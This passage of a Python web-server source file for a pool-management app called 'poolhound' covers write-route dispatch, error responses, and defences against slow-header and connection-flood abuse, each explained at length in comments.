                # two and a 503 for the rest is backpressure, not a dead
                # container.
                if not _PHOTO_SLOTS.acquire(blocking=False):
                    return self._json(503, {
                        "error": "the photo tracer is busy; try again in a moment",
                        "retry": True})
                try:
                    result, err = pool_shape.prepare_photo_bounded(raw)
                except Exception:                         # noqa: BLE001
                    # A public route: the reason goes to the log, not to a
                    # stranger. See the generic 500 below.
                    traceback.print_exc()
                    result, err = None, ("that image could not be read. JPEG, "
                                         "PNG or HEIC from a phone works best.")
                finally:
                    _PHOTO_SLOTS.release()
            finally:
                release_upload(n)
            if err:
                return self._json(400, {"error": err})
            return self._json(200, result)

        n, bad = self.content_length(64_000)
        if bad:
            return self._json(bad[0], {"error": bad[1]})
        try:
            raw = self.read_body(n, 30)
            if raw is None:
                raise ValueError("the body did not arrive")
            data = json.loads(raw or b"{}")
            if not isinstance(data, dict):
                raise ValueError
        except Exception:
            return self._json(400, {"error": "expected a JSON object"})

        # Per identity, and after the body is read so an OFF can be told
        # apart: see exempt_from_write_limit.
        if (not public_route and not exempt_from_write_limit(route, data)
                and not rate_ok(self.whoami())):
            return self._json(429, {"error": "too many writes; slow down"})

        cfg = config.load()
        # EVERY DIAGNOSTIC THESE WRITERS COMPOSE IS FOR A PERSON, and none of
        # them reached one. There was no handler here, so a LockTimeout or a
        # migrate refusal propagated out of do_POST, the socket closed with no
        # status line, and the browser's fetch() rejected with a bare network
        # error -- indistinguishable from the server going down. Measured: holding
        # the chemicals lock for 25s made a dose POST fail after 15s with
        # "Remote end closed connection without response", while the log carried
        # "another poolhound writer has held chemicals for more than 15s".
        #
        # 409, because both cases are "try again or fix the file", not "your
        # request was malformed" — and the exception's own text is the fix.
        try:
            return self._dispatch_write(route, data, cfg)
        except Exception as e:
            # A PUBLIC ROUTE GETS NO EXCEPTION TEXT. The reasoning below --
            # "the reader is the operator" -- is true of the gated routes and
            # false of the two anybody may call: {"template": [1]} posted to the
            # calculator handed a stranger the TypeError's own words, which name
            # the code's internals. The detail goes to the log either way.
            if public_route:
                traceback.print_exc()
                return self._json(500, {"error": "the calculator could not handle "
                                                 "that input", "retry": False})
            return self._write_failed(e)

    def _write_failed(self, e):
        """The answer to a gated write that raised. See do_POST."""
        if isinstance(e, locking.LockTimeout):
            return self._json(409, {"error": str(e), "retry": True})
        if isinstance(e, ValueError):
            return self._json(409, {"error": str(e), "retry": False})
        # AND EVERYTHING ELSE, because the two above were the two that had
        # been THOUGHT OF. A write handler that raises anything else closed
        # the socket with no status line, and the comment above explains
        # exactly why that is the worst possible answer — the browser cannot
        # tell it from the server going down. Measured: a sweep of type-confusion
        # bodies ({"chemical": 5}, {"measured": 5}) left 11 of 14 probes with
        # no HTTP status. _s() turns those particular ones into ordinary
        # 400s now; this is here for the next class nobody has thought of.
        #
        # 500 with the exception's own text: these routes are behind the
        # session token and a signed-in identity, the reader is the operator,
        # and a message they can quote is worth more than a tidy one. The
        # traceback goes to the log, where it is of some use.
        traceback.print_exception(e)
        return self._json(500, {
            "error": f"the server failed while handling that: "
                     f"{type(e).__name__}: {e}. The traceback is in the log.",
            "retry": False})

    def _dispatch_write(self, route, data, cfg):
        if route == "/api/chemical":
            result, err = log_chemical(data, cfg, self.whoami())
        elif route == "/api/chemical/edit":
            result, err = edit_chemical(data, cfg, self.whoami())
        elif route == "/api/chemical/delete":
            result, err = delete_chemical(data, cfg, self.whoami())
        # Under /api/chemical/ on purpose: the vhost's private matcher already
        # carries /api/chemical/*, so these are gated at the proxy by the line
        # that gates the dose routes rather than by one somebody must remember.
        elif route == "/api/chemical/stock":
            result, err = log_stock(data, cfg, self.whoami())
        elif route == "/api/chemical/stock/edit":
            result, err = edit_stock(data, cfg, self.whoami())
        elif route == "/api/chemical/stock/delete":
            result, err = delete_stock(data, cfg, self.whoami())
        elif route == "/api/pool-shape":
            result, err = save_pool_shape(data, cfg, self.whoami())
        elif route == "/api/pool-shape/compute":
            # ANSWERED HERE, NOT RENDERED. This fell through to the re-render
            # at the bottom, so every anonymous calculator press -- 30 a minute
            # per client, from anyone -- rebuilt BOTH pages from every CSV. It
            # changes nothing a page shows; it is a pure function.
            result, err = compute_pool_shape(data, cfg)
            return self._json(400 if err else 200, {"error": err} if err else result)
        elif route == "/api/notify-test":
            result, err = send_test_notification(data, cfg, self.whoami())
        elif route == "/api/notify-pause":
            result, err = pause_email(data, cfg, self.whoami())
        elif route == "/api/refresh":
            result, err = refresh_sources(data, cfg, self.whoami())
        elif route == "/api/credential":
            result, err = save_credential(data, cfg)
            if not err:
                audit.record("credential",
                             _s(data.get("service"))[:40],
                             "forgotten" if data.get("forget") else "set",
                             by=self.whoami(), cfg=cfg)
        elif route == "/api/credential/import":
            result, err = import_credentials(data, cfg, self.whoami())
        elif route == "/api/control":
            # command() issues AND audits -- the one path a schedule takes too.
            # Keys starting "_" are the server's own (a scene's off-after);
            # a request does not get to set them.
            data = {k: v for k, v in data.items() if not str(k).startswith("_")}
            result, err = command(data, cfg, self.whoami())
        elif route in ("/api/scene", "/api/scene/delete"):
            from . import scenes as _SC
            fn = _SC.save if route == "/api/scene" else _SC.delete
            result, err = fn(data, self.whoami(), cfg)
            if not err:
                audit.record(route.replace("/api/", "").replace("/", "."),
                             (result or {}).get("name") or (result or {}).get("id", ""),
                             (_SC.describe(result, cfg)[:360] if route == "/api/scene"
                              else "deleted"),
                             by=self.whoami(), cfg=cfg, id=(result or {}).get("id", ""))
                QUEUE.nudge()          # the Pi holds the scenes too: sync now
                return self._json(200, result)
        elif route in ("/api/schedule", "/api/schedule/delete"):
            from . import schedule
            fn = schedule.create if route == "/api/schedule" else schedule.cancel
            result, err = fn(data, self.whoami(), cfg)
            if not err:
                # Who arranged for the pool to be told something later, on
                # the same durable record as who told it something now.
                audit.record(route.replace("/api/", "").replace("/", "."),
                             (result or {}).get("device") or (result or {}).get("id", ""),
                             (f"{result.get('action')}={result.get('value')} "
                              f"{schedule.describe_when(result)}"
                              if route == "/api/schedule" else "cancelled"),
                             by=self.whoami(), cfg=cfg, id=(result or {}).get("id", ""))
                QUEUE.nudge()          # the Pi runs the schedules: sync now
                # Nothing on the rendered page depends on a schedule, and a
                # render is the slow part of a write: answered now.
                return self._json(200, result)
        elif route == "/api/reading":
            result, err = save_reading(data, cfg, self.whoami())
        elif route == "/api/ask":
            # The provider call blocks for as long as the model takes, on a
            # threaded server whose other handlers are short. That is acceptable
            # here and nowhere else: this is one request, made by a person who
            # pressed a button and is watching a spinner, and assistant.ask()
            # carries its own timeout so the thread cannot be held for ever.
            from . import assistant
            answer, err = assistant.ask(_s(data.get("question")), cfg)
            # Nothing on either page depends on a question, and the render is
            # the slow part of a write: answered now.
            if err:
                return self._json(400, {"error": err})
            return self._json(200, {"answer": answer,
                                    "left": assistant.budget_left()})
        elif route == "/api/lab-correction":
            result, err = save_correction(data, cfg, self.whoami())
        elif route == "/api/maintenance":
            result, err = save_maintenance(data, cfg, self.whoami())
        elif route == "/api/settings":
            result, err = save_settings(data, cfg)
            if not err:
                # WITH THE VALUES. Every other audited action records what it
                # did; settings recorded only which keys were touched, so the
                # pool volume -- "the input every dose calculation multiplies
                # through" -- could go from 12,800 to 5,000 and the permanent
                # record said "volume_gallons". Six months later, when the doses
                # stopped working, the audit could not say what it had been. The
                # saved map holds no secrets by construction: a credential is
                # not a SETTABLE key.
                _saved = (result or {}).get("saved", {})
                audit.record("settings", ",".join(sorted(_saved)),
                             ", ".join(f"{k}={v}" for k, v in sorted(_saved.items())),
                             by=self.whoami(), cfg=cfg)
        else:
            return self._json(404, {"error": "no such endpoint"})

        if err:
            return self._json(400, {"error": err})

        # Re-render so the reload the browser is about to do shows the change.
        # ONLY the routes that reach here: every one of them writes something a
        # page shows -- a CSV, config.toml, or at least a row in audit.csv,
        # which the private build's audit panel renders. The ones that change
        # nothing on a page (the calculator, the assistant, scenes, schedules)
        # answer above and never get this far.
        # BOTH builds: the public page is derived from the same CSVs, and
        # rendering only the authenticated one leaves anonymous visitors looking
        # at figures that silently stopped updating the day this deployment
        # gained a public build.
        # A failed render must not lose the write that already succeeded.
        #
        # ON THE RENDER THREAD, AND WAITED FOR. renderer.py renders a person's
        # write at once and this waits for that render before answering,
        # because the page reloads on the answer and a reload onto the previous
        # render presents stale content as confirmation. Two writes at once
        # share one render; a render that outlasts the wait is said, so the
        # page does not reload onto the old one and call it done.
        from . import renderer
        covered, why = renderer.wait(renderer.request(urgent=True))
        if why:
            result["render_error"] = why
        elif not covered:
            result["render_pending"] = True
        return self._json(200, result)

# HOW LONG ONE SOCKET OPERATION MAY BLOCK. StreamRequestHandler applies this to
# the connection, so a client that opens a socket and sends nothing is dropped
# after this rather than holding a thread for ever. The agent's command stream
# is unaffected: the server WRITES a heartbeat every HEARTBEAT_S, well inside
# it, and reads nothing after the request.
Handler.timeout = 30

# AND HOW LONG THE REQUEST LINE AND HEADERS MAY TAKE, ALL TOGETHER. A socket
# timeout is per recv, so a client sending one header byte every 29 seconds
# kept its thread -- and its connection slot -- indefinitely: slowloris. Every
# peer is Caddy, so no per-address socket limit can tell those clients apart.
# One reaper thread shuts down any connection whose headers are not complete
# by this deadline; parse_request() takes it off the list. One thread, not a
# timer per connection, because threads are what pids_limit counts.
HEADER_DEADLINE_S = 10
_header_due = {}
_header_lock = threading.Lock()
_reaper = []


def _reap():
    import socket as _socket
    while True:
        time.sleep(0.25)
        now = time.monotonic()
        with _header_lock:
            late = [c for c, due in _header_due.items() if due < now]
            for c in late:
                del _header_due[c]
        for c in late:
            try:
                c.shutdown(_socket.SHUT_RDWR)
            except OSError:
                pass


def _watch_headers(conn):
    with _header_lock:
        if not _reaper:
            t = threading.Thread(target=_reap, name="header-reaper", daemon=True)
            t.start()
            _reaper.append(t)
        _header_due[conn] = time.monotonic() + HEADER_DEADLINE_S


def _headers_done(conn):
    with _header_lock:
        _header_due.pop(conn, None)


# How many connections may be served at once. Every connection is a thread, and
# compose gives this container pids_limit 256: one client opening sockets in a
# loop used to be able to spend all of them, after which nothing -- not the
# agent, not the scheduler's own threads -- could start. Past the cap the
# answer is a 503 written straight to the socket, without a thread.
#
# RESERVED_CONNECTIONS MORE are admitted ON PROBATION once the general pool is
# full, and keep their place only if, once their headers are read, they are
# the Pi's agent presenting a valid Bearer or a write carrying the session
# token (Handler.may_use_reserve). Anything else on a reserved slot is 503. So
# a flood of anonymous connections -- which the header deadline already ages
# out -- cannot lock out the pool's own sampler or the button that switches a
# heater off.
MAX_CONNECTIONS = 64
RESERVED_CONNECTIONS = 8
_BUSY_BODY = b'{"error": "the server is busy", "retry": true}'
_BUSY = (b"HTTP/1.1 503 Service Unavailable\r\n"
         b"Content-Type: application/json\r\n"
         b"Content-Length: " + str(len(_BUSY_BODY)).encode() + b"\r\n"
         b"Retry-After: 5\r\nConnection: close\r\n\r\n" + _BUSY_BODY)


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, *a, **kw):
        self._slots = threading.BoundedSemaphore(MAX_CONNECTIONS)
        self._reserve = threading.Semaphore(RESERVED_CONNECTIONS)
        self._kind = {}
        super().__init__(*a, **kw)

    def process_request(self, request, client_address):
        if self._slots.acquire(blocking=False):
            kind = "general"
        elif self._reserve.acquire(blocking=False):
            kind = "reserve"
        else:
            try:
                request.settimeout(2)
                request.sendall(_BUSY)
            except OSError:
                pass
            self.shutdown_request(request)
            return
        self._kind[id(request)] = kind
        try:
            super().process_request(request, client_address)
        except BaseException:
            self._release(request)
            raise

    def handle_error(self, request, client_address):
        # A peer that went away -- including one the header reaper cut off --
        # is the ordinary end of a connection, not a traceback for the log.
        if isinstance(sys.exc_info()[1], (BrokenPipeError, ConnectionResetError,
                                          TimeoutError)):
            return
        super().handle_error(request, client_address)

    def _release(self, request):
        kind = self._kind.pop(id(request), None)
        if kind == "general":
            self._slots.release()
        elif kind == "reserve":
            self._reserve.release()

    def process_request_thread(self, request, client_address):
        try:
            super().process_request_thread(request, client_address)
        finally:
            self._release(request)

STARTED = dt.datetime.now().isoformat(timespec="seconds")

def main():
    cfg = config.load()
    site = config.site_dir(cfg)
    # BOTH builds, the way bin/render does it. This called render.build() with
    # no argument, which defaults to public=False and writes admin.html -- so a
    # server starting on an empty site volume tested for index.html, failed to
    # create it, and then SimpleHTTPRequestHandler fell back to a directory
    # listing: a 200 at / advertising admin.html and containing none of the
    # product. bootstrap --check's "public -> 200" passed on it.
    missing = [n for n in ("index.html", "admin.html")
               if not os.path.exists(os.path.join(site, n))]
    if missing:
        from . import render
        print(f"  rendering    {', '.join(missing)} (not in {site})")
        render.build_all()
    with Server((HOST, PORT), Handler) as httpd:
        # The scheduler belongs to the SERVING process and to no other: a
        # render or a cron job starting its own would be a second scheduler
        # firing the same 19:00 spa. Started after the socket is bound, so a
        # second server that cannot bind never gets as far as a thread.
        from . import schedule
        schedule.start()
        # And the one thread that renders after a write -- renderer.py. Only
        # here, in the serving process: anywhere else a write renders in place.
        from . import renderer
        renderer.start()
        print(f"  poolhound  http://{HOST}:{PORT}/")
        print(f"  schedule   every {schedule.TICK_S}s, in {config.DEPLOY_TZ}")
        print(f"  serving    {site}")
        print(f"  writing    {cfg['_source']} and {config.data_dir(cfg)}/chemicals.csv")
        # Say which it actually is. "loopback only" printed by a process bound
        # to 0.0.0.0 is worse than no message: it is the line somebody will
        # quote when arguing that publishing the port is harmless.
        if HOST == "0.0.0.0":
            print("  bound 0.0.0.0 — SAFE ONLY IF the port is not published; a")
            print("             proxy must terminate TLS and enforce sign-in in front")
        else:
            print("  loopback only, Host+Origin checked, writes need the session token")
        print("  ctrl-c to stop")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n  stopped")
    return 0

if __name__ == "__main__":
    sys.exit(main())
